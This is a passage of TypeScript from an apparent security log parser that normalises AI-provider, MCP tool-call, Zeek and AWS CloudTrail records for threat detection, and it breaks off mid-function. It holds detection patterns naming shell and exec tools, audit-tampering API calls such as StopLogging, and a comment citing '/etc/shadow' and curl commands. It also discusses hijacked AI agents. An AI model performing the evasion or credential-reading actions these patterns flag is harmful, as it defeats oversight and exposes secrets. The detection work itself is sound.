export function parseAIControlPlaneJson(obj: any): NormalizedLog | null {
  if (!obj || typeof obj !== "object") return null;
  const raw = JSON.stringify(obj);

  // ── AWS Bedrock model invocation logging ────────────────────────────────
  // Delivered to CloudWatch Logs / S3 with an explicit schemaType.
  if (obj.schemaType === "ModelInvocationLog" || (obj.modelId && obj.operation && obj.accountId)) {
    const gr = obj.output?.outputBodyJson?.amazon_bedrock_guardrailAction
            ?? obj.input?.inputBodyJson?.amazon_bedrock_guardrailAction
            ?? obj.guardrailAction;
    return _aiRecord({
      provider: "aws-bedrock",
      model: obj.modelId,
      operation: /converse/i.test(obj.operation ?? "") ? "chat"
               : /embed/i.test(obj.modelId ?? "") ? "embed" : "invoke",
      principal: obj.identity?.arn ?? obj.identity?.principalId,
      tokensIn: typeof obj.input?.inputTokenCount === "number" ? obj.input.inputTokenCount : undefined,
      tokensOut: typeof obj.output?.outputTokenCount === "number" ? obj.output.outputTokenCount : undefined,
      guardrail: gr ? (/interven/i.test(String(gr)) ? "intervened" : "passed") : undefined,
      resource: obj.accountId ? `account=${obj.accountId}${obj.region ? `/${obj.region}` : ""}` : undefined,
      outcome: obj.errorCode ? "error" : "success",
      extra: obj.errorCode ? `errorCode=${obj.errorCode}` : undefined,
      // A guardrail INTERVENED is the safety system reporting it stopped
      // something. Filing that at "info" puts it in the slowest batch lane and
      // under-ranks it everywhere severity is read — the same defect the
      // CrowdStrike parser had.
    }, raw, obj.errorCode || /interven/i.test(String(gr ?? "")) ? "warn" : "info");
  }

  // ── Azure OpenAI / Azure AI Foundry resource logs ───────────────────────
  // Recognised by the Cognitive Services provider in the resourceId, so this
  // never claims a non-AI Azure record.
  const rid = typeof obj.resourceId === "string" ? obj.resourceId : "";
  if (/MICROSOFT\.COGNITIVESERVICES|MICROSOFT\.MACHINELEARNINGSERVICES/i.test(rid)) {
    const p = obj.properties ?? {};
    const op = String(obj.operationName ?? "");
    const status = String(obj.resultSignature ?? obj.resultType ?? "");
    // ContentFilter / RAI annotations are Azure's guardrail verdict.
    const filtered = p.contentFilterResults ?? p.promptFilterResults ?? obj.contentFilterResults;
    const anyFiltered = filtered ? /"filtered"\s*:\s*true/i.test(JSON.stringify(filtered)) : false;
    return _aiRecord({
      provider: "azure-openai",
      model: p.modelDeploymentName ?? p.modelName ?? p.deploymentName,
      operation: /embedding/i.test(op) ? "embed"
               : /chatcompletion|completion/i.test(op) ? "chat"
               : /finetun/i.test(op) ? "fine_tune" : "invoke",
      // Deliberately NOT falling back to callerIpAddress: an address is not an
      // identity, and writing one into the principal field would make every
      // "which identity called this model" answer quietly wrong. It is already
      // carried in sourceIp.
      principal: obj.identity?.claims?.upn ?? p.callerObjectId ?? p.userPrincipalName,
      sourceIp: obj.callerIpAddress,
      guardrail: filtered ? (anyFiltered ? "intervened" : "passed") : undefined,
      resource: rid.split("/").pop(),
      outcome: /^2\d\d$/.test(status) ? "success" : status || undefined,
      extra: `operationName=${op}` + (obj.durationMs !== undefined ? ` durationMs=${obj.durationMs}` : ""),
    }, raw, /^(4|5)\d\d$/.test(status) || anyFiltered ? "warn" : "info");
  }

  // ── Google Vertex AI / Gemini via Cloud Audit Logs ──────────────────────
  const pp = obj.protoPayload;
  const svc = typeof pp?.serviceName === "string" ? pp.serviceName : "";
  if (/aiplatform\.googleapis\.com|generativelanguage\.googleapis\.com/i.test(svc)) {
    const method = String(pp.methodName ?? "");
    const resName = String(pp.resourceName ?? "");
    return _aiRecord({
      provider: "vertex-ai",
      // Vertex names the model in the resource path:
      //   projects/P/locations/L/publishers/google/models/gemini-1.5-pro
      model: /\/models\/([^/]+)/.exec(resName)?.[1],
      operation: /embed/i.test(method) ? "embed"
               : /generatecontent|predict|chat/i.test(method) ? "chat"
               : /tuning|customjob|pipeline/i.test(method) ? "fine_tune" : "invoke",
      principal: pp.authenticationInfo?.principalEmail,
      sourceIp: pp.requestMetadata?.callerIp,
      resource: /projects\/([^/]+)/.exec(resName)?.[1],
      outcome: pp.status?.code ? "error" : "success",
      extra: `methodName=${method}` + (pp.status?.message ? ` statusMessage=${pp.status.message}` : ""),
    }, raw, pp.status?.code ? "warn" : "info");
  }

  // ── OpenAI organization audit logs ──────────────────────────────────────
  // Control-plane events (key created, member added, project changed) rather
  // than per-prompt traffic. This is where an attacker's persistence in an AI
  // tenant shows up.
  if (typeof obj.id === "string" && /^audit_log[-_]/.test(obj.id) && typeof obj.type === "string" && obj.actor) {
    const act = obj.actor;
    const sensitive = /api_key|service_account|member\.(added|updated)|invite|project\.(created|archived)|scim/i.test(obj.type);
    return _aiRecord({
      provider: "openai",
      operation: "admin",
      principal: act.session?.user?.email ?? act.api_key?.user?.email ?? act.api_key?.service_account?.id ?? act.type,
      sourceIp: act.session?.ip_address,
      resource: obj.project?.name ?? obj.project?.id,
      outcome: obj.type,
      extra: `auditType=${obj.type}`,
    }, raw, sensitive ? "warn" : "info");
  }

  // ── Anthropic / Claude admin + usage records ────────────────────────────
  // Gated on an Anthropic-specific pair so this never claims generic JSON that
  // happens to carry a `model` field.
  if ((typeof obj.model === "string" && /^claude[-.]/i.test(obj.model))
      && (obj.usage || obj.stop_reason !== undefined || obj.workspace_id || obj.api_key_id)) {
    const u = obj.usage ?? {};
    return _aiRecord({
      provider: "anthropic",
      model: obj.model,
      operation: "chat",
      principal: obj.actor?.email ?? obj.user_id ?? obj.api_key_id ?? obj.workspace_id,
      tokensIn: typeof u.input_tokens === "number" ? u.input_tokens : undefined,
      tokensOut: typeof u.output_tokens === "number" ? u.output_tokens : undefined,
      resource: obj.workspace_id,
      outcome: obj.stop_reason ?? undefined,
      extra: (u.cache_read_input_tokens !== undefined ? `cacheRead=${u.cache_read_input_tokens}` : "")
        + (obj.stop_reason ? ` stopReason=${obj.stop_reason}` : ""),
    }, raw, obj.stop_reason === "refusal" ? "warn" : "info");
  }

  return null;
}

// Tool names that carry real-world authority. An agent calling these is taking
// an ACTION, not answering a question, which is the line that matters when the
// caller may itself be under someone else's control.
export const _MCP_HIGH_AUTHORITY =
  /^(?:.*_)?(?:exec|execute|run|shell|bash|command|spawn|eval|write_file|delete|remove|drop|deploy|provision|terminate|scale|grant|revoke|assume|sudo|chmod|chown|ssh|rdp|payment|transfer|send_email|post|publish|push|merge|approve)(?:_.*)?$/i;

/**
 * Model Context Protocol traffic (JSON-RPC 2.0).
 *
 * MCP is where an agent's reasoning turns into effects: `tools/call` runs code,
 * touches files, moves money. For AI-on-AI attacks this is the most consequential
 * telemetry there is — a prompt-injected or hijacked agent looks completely
 * normal at the model-invocation layer and only becomes visible HERE, at the
 * moment it reaches for a tool it has no business calling.
 *
 * The transport is a public, versioned protocol, so this parses the wire format
 * rather than any one client's log spelling.
 */
export function parseMCPJson(obj: any): NormalizedLog | null {
  if (obj?.jsonrpc !== "2.0") return null;
  const method = typeof obj.method === "string" ? obj.method : "";
  // Requests carry a method; responses carry result/error against an id. Anything
  // else is not MCP and must not be claimed — plenty of software speaks JSON-RPC.
  const isMcpMethod = /^(?:tools|resources|prompts|sampling|roots|completion|notifications|logging)\//.test(method)
    || method === "initialize";
  if (!isMcpMethod && obj.result === undefined && obj.error === undefined) return null;
  if (!isMcpMethod && !obj._mcp && !obj.server && !obj.serverName) return null;

  const p = obj.params ?? {};
  const tool = typeof p.name === "string" ? p.name : undefined;
  const uri = typeof p.uri === "string" ? p.uri : undefined;
  const client = p.clientInfo?.name ?? obj.clientInfo?.name ?? obj.client;
  const server = obj.server ?? obj.serverName ?? p.serverName;
  const isError = obj.error !== undefined || obj.result?.isError === true;

  // Arguments are the payload of the action. They are also the most sensitive
  // thing in the record, so only the argument KEYS and short scalar values are
  // surfaced — enough for a rule to see `path=/etc/shadow` or `command=curl …`
  // without copying an entire document into the log store.
  const args = p.arguments && typeof p.arguments === "object" ? p.arguments : undefined;
  const argSummary = args
    ? Object.entries(args).slice(0, 8)
        .map(([k, v]) => {
          if (v == null || typeof v === "object") return `${k}=<${v == null ? "null" : Array.isArray(v) ? "array" : "object"}>`;
          const sv = String(v);
          return `${k}=${sv.length > 160 ? sv.slice(0, 160) + "…" : sv}`;
        })
        .join(" ")
    : "";

  const operation = method === "initialize" ? "session_init"
    : method.startsWith("tools/call") ? "tool_call"
    : method.startsWith("tools/") ? "tool_discovery"
    : method.startsWith("resources/") ? "resource_read"
    : method.startsWith("prompts/") ? "prompt_fetch"
    : method.startsWith("sampling/") ? "sampling_request"
    : method || "response";

  const highAuthority = !!tool && _MCP_HIGH_AUTHORITY.test(tool);

  return _aiRecord({
    provider: "mcp",
    operation,
    tool,
    principal: typeof client === "string" ? client : undefined,
    resource: typeof server === "string" ? server : uri,
    outcome: isError ? "error" : obj.result !== undefined ? "success" : undefined,
    extra: [
      method ? `method=${method}` : "",
      uri ? `uri=${uri}` : "",
      highAuthority ? "authority=high" : "",
      argSummary ? `args{${argSummary}}` : "",
      // sampling/createMessage is the server asking the CLIENT's model to think.
      // It is the one MCP call that lets a server steer the agent, so it is
      // called out explicitly rather than left inside the method string.
      method.startsWith("sampling/") ? "serverInitiatedInference=true" : "",
    ].filter(Boolean).join(" "),
  }, JSON.stringify(obj), isError ? "warn" : highAuthority ? "warn" : "info");
}

// ══════════════════════════════════════════════════════════════════════════════
// 18. Zeek/Bro TSV logs (conn.log, dns.log, http.log)
// ══════════════════════════════════════════════════════════════════════════════

export function parseZeek(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (line.startsWith("#")) return null; // Skip header lines
  const fields = line.split("\t");
  if (fields.length < 8) return null;

  // v13 QA #11: Zeek logs forwarded via syslog often carry a log-type marker
  // ("dns", "ssl", "conn", "http") in field 1, shifting all subsequent
  // fields by one. The previous code assumed plain conn.log positions, so
  // dns/ssl logs ended up with the wrong timestamp/IPs and scored 0.
  // Detect the marker via the next field's float-parseability: in raw
  // conn.log fields[0] is the timestamp (float seconds), but in
  // forwarded-via-syslog dns.log fields[0] is "dns" and fields[1] is the
  // ts float. Adjust the offset accordingly.
  const ZEEK_LOG_TYPES = new Set(["conn", "dns", "ssl", "http", "x509", "files", "weird", "notice"]);
  let off = 0;
  if (ZEEK_LOG_TYPES.has(fields[0])) {
    off = 1;
  }
  const logType = off === 1 ? fields[0] : "conn";

  const ts = parseFloat(fields[off]);
  if (isNaN(ts)) return null;

  // Zeek's TSV logs do NOT share one column layout. conn/dns/ssl/http put
  // (orig_h, orig_p, resp_h, resp_p) at off+2..off+5, but dhcp.log is
  // (client_addr, server_addr, mac, host_name) and files.log is
  // (fuid, tx_hosts, rx_hosts, conn_uids) — so a positional read of an
  // UNMARKED record wrote a MAC ("00:0c:29:aa:bb:cc") and a Zeek UID
  // ("Cxyz789") into destinationIp, and a hostname into protocol. Verify the
  // record actually has conn shape (IP, numeric port, IP, numeric port) before
  // trusting those positions; otherwise recover the addresses by scanning and
  // emit no port/protocol rather than inventing them from the wrong columns.
  const _v4 = (v?: string) => !!v && /^\d{1,3}(\.\d{1,3}){3}$/.test(v) && v.split(".").every(o => Number(o) <= 255);
  const _num = (v?: string) => !!v && /^\d{1,5}$/.test(v);
  const connShaped = _v4(fields[off + 2]) && _num(fields[off + 3]) && _v4(fields[off + 4]) && _num(fields[off + 5]);
  const _scan = connShaped ? [] : fields.filter((f) => _v4(f));
  const srcIp   = connShaped ? fields[off + 2] : _scan[0];
  const srcPort = connShaped ? fields[off + 3] : undefined;
  const dstIp   = connShaped ? fields[off + 4] : _scan[1];
  const dstPort = connShaped ? fields[off + 5] : undefined;
  // Same shape caveat as the tuple above: off+6 is `proto` only in a
  // conn-shaped record. In dhcp.log it is the client HOSTNAME, which was being
  // written into the protocol field.
  // off+6 is a transport only in conn/dns/ssl-shaped records. weird.log is
  // conn-shaped through off+5 but puts the WEIRD NAME at off+6
  // ("unknown_HTTP_method"), which was being stored as the protocol. Zeek only
  // ever emits a short transport token here, so anything else is not a protocol.
  const proto   = connShaped ? fields[off + 6] : undefined;
  // off+6 is a transport only in conn/dns/ssl-shaped records. weird.log is
  // conn-shaped through off+5 but puts the WEIRD NAME there
  // ("unknown_HTTP_method"), and http.log puts trans_depth ("1"). The RAW value
  // is still needed below to tell http.log from conn.log, so the transport
  // allowlist is applied at emission, not here.
  const protoToken = proto && /^(?:tcp|udp|icmp|icmp6|ipv6-icmp|gre|esp|ah|sctp|unknown_transport)$/i.test(proto)
    ? proto : undefined;

  // Unmarked http.log TSV is column-compatible with conn.log up to the
  // resp_p field, but carries trans_depth (a small integer) where conn.log
  // has the proto token, followed by the HTTP method. Detect that shape so
  // http.log doesn't get mis-read as a connection record.
  let logTypeResolved = logType;
  const httpMethod = fields[off + 7];
  if (logTypeResolved === "conn" && /^\d+$/.test(proto ?? "")
      && /^(?:GET|POST|PUT|DELETE|HEAD|OPTIONS|PATCH|CONNECT|TRACE)$/i.test(httpMethod ?? "")) {
    logTypeResolved = "http";
  }

  // files.log is NOT conn-shaped: it is (ts, fuid, tx_hosts, rx_hosts,
  // conn_uids, source, depth, analyzers, mime_type, filename, …, md5, sha1,
  // sha256). An UNMARKED files record fell through to the conn branch, which
  // read mime_type as a duration and filename as a byte count — emitting
  // "zeek conn: … undefined duration=NaNs bytes=NaN" and silently dropping the
  // filename, MIME type and every file hash. Those hashes are the whole point
  // of files.log: a malware download over the wire matched nothing.
  const filesShaped = /^F[A-Za-z0-9]{4,}$/.test(fields[off + 1] ?? "")
    && _v4(fields[off + 2]) && _v4(fields[off + 3])
    && /^[a-z0-9.+-]+\/[a-z0-9.+-]+$/i.test(fields[off + 8] ?? "");
  if (logTypeResolved === "conn" && filesShaped) logTypeResolved = "files";

  // v13 QA #12: ssl.log carries the SNI server_name at column 9 (post-offset)
  // and the TLS version at column 7. Those columns hold the malicious-domain
  // signal — without surfacing them, ssl.log was getting scored as a bare
  // network connection. Extract for ssl, dns answers for dns, and a default
  // conn-shaped message otherwise.
  // Ports only exist on conn-shaped records; interpolating them unconditionally
  // printed the literal string "undefined" into the message for every other
  // Zeek log type.
  const ep = (ip?: string, port?: string) => `${ip ?? "?"}${port ? `:${port}` : ""}`;
  // Zeek writes an unset field as the single token "-" in every log type. Only
  // the files branch honoured that, so ssl/dns/http emitted the null token as
  // if it were a value — "query=-", "sni=-", a request line of "GET -". A
  // placeholder printed as a value is worse than a missing field: it reads as
  // a domain/URL to anything downstream that looks at the message.
  const zk = (v?: string) => (v && v !== "-" ? v : "");
  let zeekMsg = "";
  if (logTypeResolved === "ssl") {
    const tlsVer = fields[off + 6];
    const sni    = zk(fields[off + 9]);  // server_name field
    zeekMsg = `zeek ssl: ${ep(srcIp, srcPort)} -> ${ep(dstIp, dstPort)} ${tlsVer}${sni ? ` sni=${sni}` : ""}`;
  } else if (logTypeResolved === "dns") {
    // dns.log has an extra trans_id column (off+7) that conn/ssl/http lack, so
    // the payload is shifted one further right: query name is at off+9 (off+8 is
    // rtt) and the human-readable type qtype_name at off+13 (off+11 is
    // qclass_name). The old off+8/off+11 surfaced the RTT float and DNS class
    // instead of the queried domain — defeating the malicious-domain signal.
    //
    // rtt is optional in practice: exporters that never compute it drop the
    // column outright rather than writing the null token, which shifts the
    // whole payload one to the LEFT and made off+9 land on qclass ("-"), so the
    // queried domain — the entire reason to read dns.log — was replaced by a
    // placeholder. rtt is an interval, so it is a number or "-" and never
    // anything else; a token that is neither means the column is absent.
    const rttTok = fields[off + 8] ?? "";
    const dnsShift = /^(?:\d+(?:\.\d+)?|-)$/.test(rttTok) ? 0 : -1;
    const query  = zk(fields[off + 9  + dnsShift]);
    const qtype  = zk(fields[off + 13 + dnsShift]);
    zeekMsg = `zeek dns: ${ep(srcIp)} -> ${ep(dstIp)}${query ? ` query=${query}` : ""}${qtype ? ` type=${qtype}` : ""}`;
  } else if (logTypeResolved === "http") {
    const host = zk(fields[off + 8]);
    const uri  = zk(fields[off + 9]);
    const target = `${host}${uri}`;
    zeekMsg = `zeek http: ${ep(srcIp, srcPort)} -> ${ep(dstIp, dstPort)} ${httpMethod}${target ? ` ${target}` : ""}`;
  } else if (logTypeResolved === "files") {
    const clean = zk;
    const carrier = clean(fields[off + 5]);
    const mime    = clean(fields[off + 8]);
    const fname   = clean(fields[off + 9]);
    const seen    = parseInt(fields[off + 13] ?? "");
    const hashes  = [fields[off + 19], fields[off + 20], fields[off + 21]]
      .filter((h): h is string => !!h && /^[a-f0-9]{32}$|^[a-f0-9]{40}$|^[a-f0-9]{64}$/i.test(h));
    zeekMsg = `zeek files: ${ep(srcIp)} -> ${ep(dstIp)}`
      + (carrier ? ` via=${carrier}` : "")
      + (fname ? ` filename=${fname}` : "")
      + (mime ? ` mime=${mime}` : "")
      + (Number.isFinite(seen) ? ` bytes=${seen}` : "")
      + (hashes.length ? ` hash=${hashes.join(" hash=")}` : "");
  } else {
    // Only surface duration/bytes when the columns actually hold numbers —
    // a non-conn record that reaches here used to emit "duration=NaNs bytes=NaN",
    // which is a fabricated measurement, not a missing one.
    const duration  = parseFloat(fields[off + 8] ?? "");
    const origBytes = parseInt(fields[off + 9] ?? "");
    zeekMsg = `zeek ${logTypeResolved}: ${ep(srcIp, srcPort)} -> ${ep(dstIp, dstPort)}${protoToken ? ` ${protoToken}` : ""}${Number.isFinite(duration) ? ` duration=${duration}s` : ""}${Number.isFinite(origBytes) ? ` bytes=${origBytes}` : ""}`;
  }

  // conn.log's conn_state (col 11 after src/dst tuple: SF/REJ/S0/RSTO…) is
  // the connection outcome — the closest thing conn records have to an
  // action. http.log's method IS the request action.
  const connState = fields[off + 11];
  // The comment above claimed "http.log's method IS the request action". It is
  // not: a method says what was requested, not whether it was allowed, and Zeek
  // is an OBSERVER — it permits and refuses nothing, which is the property
  // tests/observer-parsers-invent-no-verdict.ts exists to keep. So `action=GET`
  // read as a verdict, on a record whose verdict is that there is none. The
  // method moves to the column that means it (fields.httpMethod) and the action
  // stays empty. conn_state is different and stays: SF, REJ, RSTO and S0 are
  // the connection's own outcome, which is the closest thing a conn record has.
  const zeekAction = logTypeResolved === "conn" && connState && connState !== "-" && /^[A-Za-z0-9]{1,8}$/.test(connState)
    ? connState
    : undefined;
  const zeekMethod = logTypeResolved === "http" && typeof httpMethod === "string"
    && /^[A-Za-z]{3,10}$/.test(httpMethod) ? httpMethod.toUpperCase() : undefined;
  // The conn fields a JSON Zeek record lands and this TSV line did not: the
  // source port on any conn-shaped record, and on conn.log the duration
  // (off+8), orig_bytes (off+9) and resp_bytes (off+10). Only a numeric column
  // counts — "-" is Zeek's null — and the spellings are ExNorm ingest keys, so
  // `where source.port = …` and `destination.bytes > …` hold on both shapes.
  const zeekConnFields: Record<string, number> = {};
  if (connShaped) {
    const zn = (v: string | undefined) => (v != null && /^\d+(?:\.\d+)?$/.test(v) ? Number(v) : undefined);
    const zsp = zn(srcPort); if (zsp !== undefined) zeekConnFields.src_port = zsp;
    if (logTypeResolved === "conn") {
      const zd = zn(fields[off + 8]); if (zd !== undefined) zeekConnFields.duration = zd;
      const zob = zn(fields[off + 9]); if (zob !== undefined) zeekConnFields.orig_bytes = zob;
      const zrb = zn(fields[off + 10]); if (zrb !== undefined) zeekConnFields.resp_bytes = zrb;
    }
  }

  return {
    timestamp: vendorTime(ts * 1000),
    source: "zeek",
    level: "info",
    category: logTypeResolved === "dns" ? "dns" : logTypeResolved === "ssl" ? "encrypted" : "network",
    message: zeekMsg,
    sourceIp: safeIp(srcIp),
    destinationIp: safeIp(dstIp),
    port: safePort(dstPort),
    // For ssl records, fields[off+6] is the TLS VERSION (e.g. "TLSv12"), not a
    // transport — SSL/TLS is always over TCP. Writing the version into `protocol`
    // corrupted protocol analytics; the version stays in the message.
    protocol: safeProto(logTypeResolved === "http" ? "http" : logTypeResolved === "ssl" ? "tcp" : protoToken),
    action: zeekAction,
    ...(zeekMethod || Object.keys(zeekConnFields).length
      ? { fields: { ...zeekConnFields, ...(zeekMethod ? { httpMethod: zeekMethod } : {}) } }
      : {}),
    rawLine: line,
    parserUsed: `zeek-${logTypeResolved}`,
  };
}

// ══════════════════════════════════════════════════════════════════════════════
// 20. AWS CloudTrail
// ══════════════════════════════════════════════════════════════════════════════

// A few CloudTrail detection rules key off values that live in requestParameters, not
// the operation name — e.g. the opened port for AuthorizeSecurityGroupIngress (rule
// cloud-aws-009 needs "22") or the "restore"/"all" attribute of a public RDS snapshot
// (cloud-aws-012 needs "restore"). The correlation engine only sees normalized fields,
// so parseCloudTrail must surface those requestParameters into `message` or the rules
// can never fire. Scoped to the events that need it (mirrors the GCP marker enrichment)
// to avoid bloating every CloudTrail message. Collects a bounded set of scalar leaves.
export const REQ_MARKER_EVENTS = new Set([
  "AuthorizeSecurityGroupIngress", "RevokeSecurityGroupIngress",
  "ModifyDBSnapshotAttribute", "ModifyDBClusterSnapshotAttribute",
]);

// WHICH resource was touched. "GetSecretValue by jmalik" without the secret's
// name is the Azure Key Vault defect on the AWS side: the one fact an
// investigation needs — prod/payments/db-password vs a test secret, which
// instance an SSM session opened, which trail StopLogging silenced — sat in
// requestParameters and never surfaced. A fixed key list, never a broad dump,
// so nothing secret-VALUED can ride along (these keys all name resources).
export function cloudTrailResourceMarker(obj: any): string {
  const rp = obj?.requestParameters;
  if (!rp || typeof rp !== "object") return "";
  // SSM SendCommand names its targets in `instanceIds` (an ARRAY) and never in
  // `instanceId`, so remote command execution across a fleet surfaced no
  // resource at all — "SendCommand by jrivera" and nothing else. The document
  // name is what separates arbitrary shell execution (AWS-RunShellScript) from
  // ordinary patch automation, and it is the field a rule keys on.
  //
  // The `parameters.commands` array — the shell actually run — is deliberately
  // NOT surfaced. It is caller-supplied free text, and people do pass
  // credentials through it; the fixed key list above exists precisely so that
  // no secret-VALUED field can ride along into the message. Naming the
  // document and the targets says what happened without that risk.
  const idList = Array.isArray(rp.instanceIds)
    ? rp.instanceIds.filter((x: unknown) => typeof x === "string").slice(0, 3).join(",")
    : undefined;
  const v = rp.secretId ?? rp.parameterName ?? rp.keyId ?? rp.target ?? rp.trailName
    ?? rp.functionName ?? rp.tableName ?? rp.queueUrl ?? rp.roleArn ?? rp.instanceId
    ?? (rp.bucketName && rp.key ? `${rp.bucketName}/${rp.key}` : rp.bucketName) ?? rp.name
    ?? (rp.documentName && idList ? `${rp.documentName} on ${idList}` : rp.documentName ?? idList)
    ?? (rp.policyId && rp.targetId ? `${rp.policyId} on ${rp.targetId}` : rp.policyId);
  return typeof v === "string" && v ? ` resource=${v.slice(0, 120)}` : "";
}

// Defense-evasion and audit-tampering verbs — the CloudTrail events an
// attacker performs precisely so that LATER events are not seen. They carry no
// errorCode (they succeed), so the isError path filed them at "info": a
// StopLogging or LeaveOrganization sat below every alerting threshold.
// …and the guardrail removals belong to the same class. Deleting a permissions
// boundary takes the cap off what a role may do; stopping Config or deleting a
// log group removes the record of what it then does. All succeed, all carry no
// errorCode, and all sat at "info" — the quietest possible entry for the step
// that makes the next step invisible.
export const CT_EVASION = /^(StopLogging|DeleteTrail|UpdateTrail|PutEventSelectors|DeleteFlowLogs|LeaveOrganization|DeactivateMFADevice|DeleteAlarms|DisableAlarmActions|DeleteDetector|DisassociateFromMasterAccount|DisassociateFromAdministratorAccount|StopMonitoringMembers|DeleteMembers|DisableEbsEncryptionByDefault|DeleteRolePermissionsBoundary|DeleteUserPermissionsBoundary|DeleteAccountPublicAccessBlock|StopConfigurationRecorder|DeleteConfigurationRecorder|DeleteDeliveryChannel|DeleteConfigRule|DisableSecurityHub|DeleteLogGroup|DeleteLogStream|ScheduleKeyDeletion|DisableKey)$/;
export function cloudTrailReqMarkers(obj: any): string {
  if (!obj?.requestParameters || !REQ_MARKER_EVENTS.has(obj.eventName)) return "";
  const vals: string[] = [];
  // The walk used to emit bare LEAF VALUES and throw every key away. For the two
  // events in this set that is not a cosmetic loss — it erases the direction of
  // the change. ModifyDBSnapshotAttribute carries the grant in `valuesToAdd` and
  // the revoke in `valuesToRemove` under one eventName, so
  //   {attributeName:"restore", valuesToAdd:["all"]}       → req:[… restore all]
  //   {attributeName:"restore", valuesToRemove:["all"]}    → req:[… restore all]
  // came out byte-for-byte identical. Making a snapshot public and putting it
  // back private were the same event to every rule downstream, and so was
  // sharing it with one named partner account. Keeping `key=value` restores the
  // only discriminator there is. `contains` matches on the bare token still hit
  // (`restore` matches `attributeName=restore`, `22` matches `fromPort=22`), so
  // no existing rule loses its match.
  const walk = (v: any, key: string, depth: number): void => {
    if (depth > 6 || vals.length > 24 || v == null) return;
    if (Array.isArray(v)) { for (const e of v) walk(e, key, depth + 1); return; }
    if (typeof v === "object") { for (const k of Object.keys(v)) walk(v[k], k, depth + 1); return; }
    const s = String(v);
    // `items` is AWS's array wrapper, not a field name — it would label every
    // nested scalar `items=…` and say nothing.
    if (s && s.length <= 40) vals.push(key && key !== "items" ? `${key}=${s}` : s);
  };
  walk(obj.requestParameters, "", 0);
  return vals.length ? ` req:[${vals.join(" ")}]`.slice(0, 240) : "";
}

// Compact SEMANTIC markers for the specific discriminating token that shipped
// out-of-box CloudTrail rules AND on. The generic value-dump above can't surface
// these — the token often lives deeper than the 40-char scalar cap (a policy ARN)
// or is an object KEY (createVolumePermission.add), never a value. Each marker is
// gated on the exact eventName + a precise requestParameters check, so it only
// fires when the malicious condition is truly present (no rule over-broadening).
// The TARGET principal of an identity mutation, and the cross-account hop of a role
// assumption. `user` carries the ACTOR; without the target, CreateAccessKey for a
// backdoor service account looks the same as a user rotating their own key, and a
// cross-account AssumeRole into a DIFFERENT account — a lateral-movement primitive —
// shows only the caller.
export function cloudTrailTargetMarkers(obj: any): string {
  const rp = obj?.requestParameters;
  if (!rp) return "";
  const bits: string[] = [];
  const actor = String(obj?.userIdentity?.userName ?? "");
  if (typeof rp.userName === "string" && rp.userName && rp.userName !== actor) bits.push(`target=${rp.userName}`);
  if (typeof rp.roleName === "string" && rp.roleName) bits.push(`targetRole=${rp.roleName}`);
  if (typeof rp.policyArn === "string" && rp.policyArn) bits.push(`policy=${rp.policyArn}`);
  if (typeof rp.roleArn === "string" && rp.roleArn) {
    bits.push(`assumedRole=${rp.roleArn}`);
    // arn:aws:iam::<account>:role/<name> — a different account is the hop worth seeing.
    const target = rp.roleArn.split(":")[4];
    const caller = obj?.userIdentity?.accountId ?? obj?.recipientAccountId;
    if (target && caller && target !== caller) bits.push(`crossAccount=${caller}->${target}`);
  }
  if (typeof rp.roleSessionName === "string" && rp.roleSessionName) bits.push(`session=${rp.roleSessionName}`);
  // WHO THE ROLE NOW TRUSTS. A trust policy is the door; `targetRole=` above
  // names the door and says nothing about who was handed a key. On the message
  // alone, three very different UpdateAssumeRolePolicy calls were identical:
  // a role opened to an unrelated AWS account (a durable backdoor that survives
  // every credential rotation on this side), a role opened to `Principal: "*"`
  // (opened to the entire internet), and Terraform attaching lambda.amazonaws.com
  // to an application role (what the API is for, thousands of times a year).
  //
  // Only the PRINCIPAL is surfaced, never the document. A trust policy is small
  // but it is still attacker-supplied text, and rendering it whole would let a
  // crafted Condition or Sid write arbitrary content into the message, the
  // alert, and every downstream copy of both.
  if (/^(UpdateAssumeRolePolicy|CreateRole)$/.test(String(obj?.eventName ?? ""))) {
    const rawDoc = rp.policyDocument ?? rp.assumeRolePolicyDocument;
    if (typeof rawDoc === "string" && rawDoc.length <= 20_000) {
      // CloudTrail delivers this URL-encoded on some paths and raw on others.
      let doc: any = null;
      for (const candidate of [rawDoc, (() => { try { return decodeURIComponent(rawDoc); } catch { return rawDoc; } })()]) {
        try { doc = JSON.parse(candidate); break; } catch { /* try the next form */ }
      }
      const stmts = Array.isArray(doc?.Statement) ? doc.Statement : doc?.Statement ? [doc.Statement] : [];
      const caller = String(obj?.userIdentity?.accountId ?? obj?.recipientAccountId ?? "");
      const seen = new Set<string>();
      for (const st of stmts) {
        if (String(st?.Effect ?? "") !== "Allow") continue;
        const princ = st?.Principal;
        const aws = princ?.AWS ?? princ?.aws;
        for (const v of (Array.isArray(aws) ? aws : aws !== undefined ? [aws] : [])) {
          const val = String(v);
          if (val === "*") { seen.add("trustsPrincipal=*"); continue; }
          const acct = val.split(":")[4];
          if (!acct) continue;
          seen.add(`trustsAccount=${acct}`);
          if (caller && acct !== caller) seen.add(`trustsExternalAccount=${acct}`);
        }
        const svc = princ?.Service ?? princ?.service;
        for (const v of (Array.isArray(svc) ? svc : svc !== undefined ? [svc] : [])) {
          seen.add(`trustsService=${String(v).slice(0, 80)}`);
        }
        if (princ === "*") seen.add("trustsPrincipal=*");
      }
      for (const b of seen) bits.push(b);
    }
  }
  // S3 data events are the primary telemetry for cloud data exfiltration (T1530),
  // and the bucket and object key appeared in no normalized field: no rule or hunt
  // could scope to a sensitive bucket, no per-bucket threshold was possible, and
  // "AWS S3 Bucket Made Public" fired without naming the bucket it had exposed.
  if (typeof rp.bucketName === "string" && rp.bucketName) bits.push(`bucket=${rp.bucketName}`);
  // canonicalObjectIdentity, not slice(0, 200): the clipped text was ALSO the
  // detection identity, so distinct objects under a long shared prefix counted
  // as one (audit M-05). The message keeps the same readable head and agrees
  // with fields.objectKey below.
  if (typeof rp.key === "string" && rp.key) bits.push(`objectKey=${canonicalObjectIdentity(rp.key)}`);
  // PutBucketAcl / PutBucketPolicy carry the grant that makes a bucket public.
  if (typeof rp["x-amz-acl"] === "string" && rp["x-amz-acl"]) bits.push(`acl=${rp["x-amz-acl"]}`);
  return bits.length ? " " + bits.join(" ") : "";
}

export function cloudTrailSemanticMarkers(obj: any): string {
  const ev = obj?.eventName;
  const rp = obj?.requestParameters;
  if (!ev) return "";
  // A FOREIGN ACCOUNT ACTUALLY USED A SHARED SNAPSHOT. AWS writes this event into the
  // OWNER's trail when somebody else creates a volume from their snapshot, so its
  // presence is the exfiltration happening rather than merely being authorised — and
  // it reached no rule in the library. It is handled BEFORE the requestParameters
